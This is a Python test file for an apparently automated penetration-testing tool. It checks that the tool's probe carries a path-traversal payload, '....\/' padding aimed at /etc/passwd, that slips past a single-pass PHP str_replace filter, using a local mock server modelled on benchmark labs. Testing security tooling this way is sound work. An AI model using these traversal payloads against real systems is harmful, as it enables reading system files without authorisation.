"""Path traversal that survives the single-pass filter these labs actually ship.

The oracle already lives in core.diff_scorer: `root:x:0:0:` present in a crafted response and
absent from the baseline. What was missing was sending a payload that reaches the file. The
obvious `../../../../etc/passwd` loses to one `str_replace`, and so does the usual `....//`
bypass, because the same call also strips `./`.

Reading /etc/passwd needs no knowledge of the application and no flag. Both of the benchmark's
labs of this shape name a flag file in their description, and guessing that name proves nothing
about the vulnerability either way.
"""

from __future__ import annotations

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import threading
from urllib.parse import parse_qs, urlparse

from sage.core.planner_payloads import differential_probe_params_at
from sage.execution.http_runner import HTTPRunner

# Mirrors XBEN-079 / XBEN-028: `str_replace(['../', './', '..\\', '.\\'], '', $id)`, applied
# once, each needle in turn over the running result.
_NEEDLES = ("../", "./", "..\\", ".\\")

_PASSWD = "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
_POST = "<html><body><h1>A post</h1><p>Body text.</p></body></html>"
_NOT_FOUND = "<html><body><p>Post not found.</p></body></html>"


def _php_single_pass(value: str) -> str:
    for needle in _NEEDLES:
        value = value.replace(needle, "")
    return value


def _serve():
    class _Handler(BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            raw = (parse_qs(urlparse(self.path).query).get("id") or [""])[0]
            resolved = "posts/" + _php_single_pass(raw)
            if resolved == "posts/../../../../etc/passwd":
                body = (_PASSWD + _POST).encode()
            elif resolved in ("posts/", "posts/1"):
                body = _POST.encode()
            else:
                body = _NOT_FOUND.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            return

    server = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    host, port = server.server_address
    return server, f"http://{host}:{port}"


def test_the_plain_traversal_payload_is_defeated_by_the_filter():
    """States the problem the second payload exists for."""
    assert _php_single_pass("../../../../etc/passwd") == "etc/passwd"
    assert _php_single_pass("....//....//etc/passwd") == "..etc/passwd"


def test_the_backslash_padded_payload_survives_the_filter():
    """Removing `..\\` from `....\\/` leaves `../`, which the `./` rule cannot reach."""
    assert _php_single_pass("....\\/....\\/....\\/....\\/etc/passwd") == "../../../../etc/passwd"


def test_differential_probe_carries_both_traversal_forms():
    payloads = differential_probe_params_at("http://example.com/post.php", "id", "query", "1")["payloads"]
    assert "../../../../etc/passwd" in payloads
    assert "....\\/....\\/....\\/....\\/etc/passwd" in payloads


def test_file_read_is_confirmed_through_the_filter():
    server, base = _serve()
    try:
        params = differential_probe_params_at(f"{base}/post.php", "id", "query", "1")
        result = HTTPRunner().run(
            {"tool": "differential_probe", "target": base, "params": params},
            {"runners": {"builtin": {"kind": "differential_probe"}}},
        )
        confirmed = [
            item["value"]
            for item in (result.get("observations") or [])
            if item.get("type") == "diff_finding" and item.get("status") == "confirmed"
        ]
        assert "ArbitraryFileRead" in confirmed, result["stdout"]
    finally:
        server.shutdown()
        server.server_close()
